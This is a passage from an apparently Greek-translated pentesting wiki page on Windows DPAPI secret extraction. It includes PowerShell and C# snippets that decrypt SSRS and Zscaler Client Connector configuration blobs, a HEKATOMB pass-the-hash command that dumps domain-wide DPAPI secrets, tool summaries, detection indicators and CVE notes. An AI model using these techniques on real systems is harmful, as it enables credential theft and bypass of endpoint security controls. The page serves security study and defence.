$blob = [Convert]::FromBase64String($b64)
$plain = [Security.Cryptography.ProtectedData]::Unprotect($blob, $null, 'LocalMachine')
[Text.Encoding]::UTF8.GetString($plain)
```

Ένα κενό ή απόν `Dsn` δεν παρέχει τίποτα σε αυτήν τη μέθοδο για αποκρυπτογράφηση.<sup>[[15]](#references)</sup> Μια αποκρυπτογραφημένη συμβολοσειρά σύνδεσης δεν περιέχει **απαραίτητα** επαναχρησιμοποιήσιμο κωδικό πρόσβασης: το SSRS μπορεί να χρησιμοποιεί τον λογαριασμό υπηρεσίας του, ή ένας ρυθμισμένος λογαριασμός τομέα μπορεί να έχει ξεχωριστές ρυθμίσεις `LogonUser`, `LogonDomain` και `LogonCred`.<sup>[[15]](#references)</sup> Η αντιγραφή μόνο της κρυπτογραφημένης τιμής σε άλλο μηχάνημα δεν παρέχει σε αυτό το μηχάνημα το κλειδί προστασίας του αρχικού κεντρικού υπολογιστή.<sup>[[14]](#references)</sup>

Για άλλους τρόπους πρόσβασης σε SQL Server, δείτε το [MSSQL pentesting](../../network-services-pentesting/pentesting-mssql-microsoft-sql-server/).

## <span class="translation-source-anchor" id="other-tools"></span>Άλλα εργαλεία

### HEKATOMB

Το [**HEKATOMB**](https://github.com/Processus-Thief/HEKATOMB) είναι ένα εργαλείο που αυτοματοποιεί την εξαγωγή όλων των χρηστών και υπολογιστών από τον κατάλογο LDAP και την εξαγωγή του εφεδρικού κλειδιού του ελεγκτή τομέα μέσω RPC. Στη συνέχεια, το σενάριο θα εντοπίσει τις διευθύνσεις IP όλων των υπολογιστών και θα εκτελέσει smbclient σε όλους για να ανακτήσει όλα τα DPAPI blobs όλων των χρηστών και να αποκρυπτογραφήσει τα πάντα με το εφεδρικό κλειδί του τομέα.

`python3 hekatomb.py -hashes :ed0052e5a66b1c8e942cc9481a50d56 DOMAIN.local/administrator@10.0.0.1 -debug -dnstcp`

Με τη λίστα υπολογιστών που εξήχθη από το LDAP, μπορείτε να εντοπίσετε κάθε υποδίκτυο, ακόμα κι αν δεν τα γνωρίζατε !

### DonPAPI 2.x (2024-05)

Το [**DonPAPI**](https://github.com/login-securite/DonPAPI) μπορεί να εξάγει αυτόματα μυστικά που προστατεύονται από το DPAPI. Η έκδοση 2.x εισήγαγε:<sup>[[9]](#references)</sup>

* Παράλληλη συλλογή blobs από εκατοντάδες κεντρικούς υπολογιστές
* Ανάλυση masterkeys **context 3** και ενσωμάτωση αυτόματης αποκρυπτογράφησης με Hashcat
* Υποστήριξη κρυπτογραφημένων cookies Chrome «App-Bound» (βλ. επόμενη ενότητα)
* Μια νέα λειτουργία **`--snapshot`** για επαναλαμβανόμενη διερεύνηση των endpoints και σύγκριση των blobs που δημιουργήθηκαν πρόσφατα 

### DPAPISnoop

Το [**DPAPISnoop**](https://github.com/Leftp/DPAPISnoop) είναι ένας αναλυτής C# για αρχεία masterkey/credential/vault, ο οποίος μπορεί να εξάγει μορφές Hashcat/JtR και να εκκινεί προαιρετικά αυτόματα την αποκρυπτογράφηση. Υποστηρίζει πλήρως τις μορφές masterkey μηχανήματος και χρήστη έως και τα Windows 11 24H1.<sup>[[8]](#references)</sup>


## <span class="translation-source-anchor" id="common-detections"></span>Συνήθεις ενδείξεις

- Πρόσβαση σε αρχεία στους καταλόγους `C:\Users\*\AppData\Roaming\Microsoft\Protect\*`, `C:\Users\*\AppData\Roaming\Microsoft\Credentials\*` και σε άλλους καταλόγους που σχετίζονται με το DPAPI.
    - Ιδίως μέσω κοινόχρηστου πόρου δικτύου όπως οι **C$** ή **ADMIN$**.
- Χρήση των **Mimikatz**, **SharpDPAPI** ή παρόμοιων εργαλείων για πρόσβαση στη μνήμη LSASS ή εξαγωγή masterkeys.
- Συμβάν **4662**: *Εκτελέστηκε μια λειτουργία σε ένα αντικείμενο* – μπορεί να συσχετιστεί με πρόσβαση στο αντικείμενο **`BCKUPKEY`** .
- Συμβάν **4673/4674** όταν μια διεργασία ζητά το *SeTrustedCredManAccessPrivilege* (Credential Manager)

---
### <span class="translation-source-anchor" id="2023-2025-vulnerabilities--ecosystem-changes"></span>Ευπάθειες και αλλαγές στο οικοσύστημα, 2023–2025

* **CVE-2023-36004 – Παραποίηση ασφαλούς καναλιού Windows DPAPI** (Νοέμβριος 2023). Ένας εισβολέας με πρόσβαση στο δίκτυο μπορούσε να εξαπατήσει ένα μέλος του τομέα ώστε να ανακτήσει ένα κακόβουλο εφεδρικό κλειδί DPAPI, επιτρέποντας την αποκρυπτογράφηση των masterkeys χρηστών. Διορθώθηκε στην αθροιστική ενημέρωση του Νοεμβρίου 2023 – οι διαχειριστές πρέπει να διασφαλίζουν ότι οι DC και οι σταθμοί εργασίας έχουν εγκατεστημένες όλες τις ενημερώσεις.<sup>[[4]](#references)</sup>
* Η κρυπτογράφηση cookies «App-Bound» του **Chrome 127** (Ιούλιος 2024) αντικατέστησε την παλαιότερη προστασία που βασιζόταν αποκλειστικά στο DPAPI, προσθέτοντας ένα επιπλέον κλειδί αποθηκευμένο στο **Credential Manager** του χρήστη. Η αποκρυπτογράφηση cookies εκτός σύνδεσης απαιτεί πλέον τόσο το masterkey DPAPI όσο και το **κλειδί εφαρμογής με περίβλημα GCM**. Τα SharpChrome v2.3 και DonPAPI 2.x μπορούν να ανακτήσουν το πρόσθετο κλειδί όταν εκτελούνται στο πλαίσιο χρήστη.<sup>[[5]](#references)</sup>


### <span class="translation-source-anchor" id="case-study-zscaler-client-connector--custom-entropy-derived-from-sid"></span>Μελέτη περίπτωσης: Zscaler Client Connector – προσαρμοσμένη εντροπία που προκύπτει από το SID

Το Zscaler Client Connector αποθηκεύει αρκετά αρχεία ρυθμίσεων στον κατάλογο `C:\ProgramData\Zscaler` (π.χ. `config.dat`, `users.dat`, `*.ztc`, `*.mtt`, `*.mtc`, `*.mtp`).  Κάθε αρχείο κρυπτογραφείται με **DPAPI (εμβέλεια μηχανήματος)** , αλλά ο προμηθευτής παρέχει **προσαρμοσμένη εντροπία** η οποία *υπολογίζεται κατά τον χρόνο εκτέλεσης* αντί να αποθηκεύεται στον δίσκο.<sup>[[1]](#references)</sup>

Η εντροπία ανασυντίθεται από δύο στοιχεία:

1. Ένα ενσωματωμένο, σταθερά καθορισμένο μυστικό μέσα στο `ZSACredentialProvider.dll`.
2. Το **SID** του λογαριασμού Windows στον οποίο ανήκει η διαμόρφωση.

Ο αλγόριθμος που υλοποιείται στο DLL είναι ισοδύναμος με:

```csharp
byte[] secret = Encoding.UTF8.GetBytes(HARDCODED_SECRET);
byte[] sid    = Encoding.UTF8.GetBytes(CurrentUserSID);

// XOR the two buffers byte-by-byte
byte[] tmp = new byte[secret.Length];
for (int i = 0; i < secret.Length; i++)
    tmp[i] = (byte)(sid[i] ^ secret[i]);

// Split in half and XOR both halves together to create the final entropy buffer
byte[] entropy = new byte[tmp.Length / 2];
for (int i = 0; i < entropy.Length; i++)
    entropy[i] = (byte)(tmp[i] ^ tmp[i + entropy.Length]);
```

Επειδή το μυστικό είναι ενσωματωμένο σε ένα DLL που μπορεί να διαβαστεί από τον δίσκο, **κάθε τοπικός εισβολέας με δικαιώματα SYSTEM μπορεί να αναδημιουργήσει την εντροπία για οποιοδήποτε SID** και να αποκρυπτογραφήσει τα blobs εκτός σύνδεσης:

```csharp
byte[] blob = File.ReadAllBytes(@"C:\ProgramData\Zscaler\<SID>++config.dat");
byte[] clear = ProtectedData.Unprotect(blob, RebuildEntropy(secret, sid), DataProtectionScope.LocalMachine);
Console.WriteLine(Encoding.UTF8.GetString(clear));
```

Η αποκρυπτογράφηση αποδίδει ολόκληρη τη διαμόρφωση JSON, συμπεριλαμβανομένων όλων των **ελέγχων κατάστασης συσκευής** και των αναμενόμενων τιμών τους – πληροφορίες ιδιαίτερα χρήσιμες για την προσπάθεια παράκαμψης ελέγχων από την πλευρά του πελάτη.

> ΣΥΜΒΟΥΛΗ: Τα άλλα κρυπτογραφημένα τεχνουργήματα (`*.mtt`, `*.mtp`, `*.mtc`, `*.ztc`) προστατεύονται με DPAPI **χωρίς** εντροπία (μηδενικά bytes `16`). Επομένως, μπορούν να αποκρυπτογραφηθούν απευθείας με το `ProtectedData.Unprotect`, μόλις αποκτηθούν δικαιώματα SYSTEM.

## <span class="translation-source-anchor" id="references"></span>Πηγές

- [1] [Synacktiv – Πρέπει να εμπιστεύεστε το zero trust σας; Παράκαμψη των ελέγχων κατάστασης Zscaler](https://www.synacktiv.com/en/publications/should-you-trust-your-zero-trust-bypassing-zscaler-posture-checks.html)
- [2] [Μυστικά DPAPI. Ανάλυση ασφάλειας και ανάκτηση δεδομένων στο DPAPI](https://www.passcape.com/index.php?section=docsys&cmd=details&id=28#13)
- [3] [Ανάγνωση κρυπτογραφημένων μυστικών DPAPI με Mimikatz και C++](https://www.ired.team/offensive-security/credential-access-and-credential-dumping/reading-dpapi-encrypted-secrets-with-mimikatz-and-c++#using-dpapis-to-encrypt-decrypt-data-in-c)
- [4] [CVE-2023-36004 - Ευπάθεια πλαστογράφησης στο Windows DPAPI (Data Protection Application Programming Interface)](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2023-36004)
- [5] [Βελτίωση της ασφάλειας των cookie του Chrome στα Windows](https://security.googleblog.com/2024/07/improving-security-of-chrome-cookies-on.html)
- [6] [EntropyCapture: Απλή εξαγωγή προαιρετικής εντροπίας DPAPI](https://specterops.io/blog/2022/05/18/entropycapture-simple-extraction-of-dpapi-optional-entropy/)
- [7] [Σημειώσεις έκδοσης του hashcat v6.2.6](https://github.com/Hashcat/Hashcat/releases/tag/v6.2.6)
- [8] [DPAPISnoop – Αποθετήριο GitHub](https://github.com/Leftp/DPAPISnoop)
- [9] [DonPAPI 2.0.1 – Σελίδα έργου στο PyPI](https://pypi.org/project/donpapi/2.0.0/)
- [10] [Impacket – dpapi.py](https://github.com/fortra/impacket)
- [11] [HTB Puppy: Κατάχρηση ACL στο AD, παραβίαση Argon2 του KeePassXC και αποκρυπτογράφηση DPAPI έως τον διαχειριστή DC](https://0xdf.gitlab.io/2025/09/27/htb-puppy.html)
- [12] [GhostPack SharpDPAPI/SharpChrome – Χρήση και επιλογές](https://github.com/GhostPack/SharpDPAPI)
- [13] [CyberStrikeAI στην πράξη: Η χρήση της τεχνητής νοημοσύνης σε πραγματικές επιθέσεις κατά οργανισμών](https://securelist.com/tr/cyberstrikeai-attacks/121715)
- [14] [Microsoft Learn - Αποθήκευση κρυπτογραφημένων δεδομένων διακομιστή αναφορών](https://learn.microsoft.com/en-us/sql/reporting-services/install-windows/ssrs-encryption-keys-store-encrypted-report-server-data?view=sql-server-ver16)
- [15] [Microsoft Learn - Αρχείο διαμόρφωσης RSReportServer.config](https://learn.microsoft.com/en-us/sql/reporting-services/report-server/rsreportserver-config-configuration-file?view=sql-server-ver17)

{{#include ../../banners/hacktricks-training.md}}
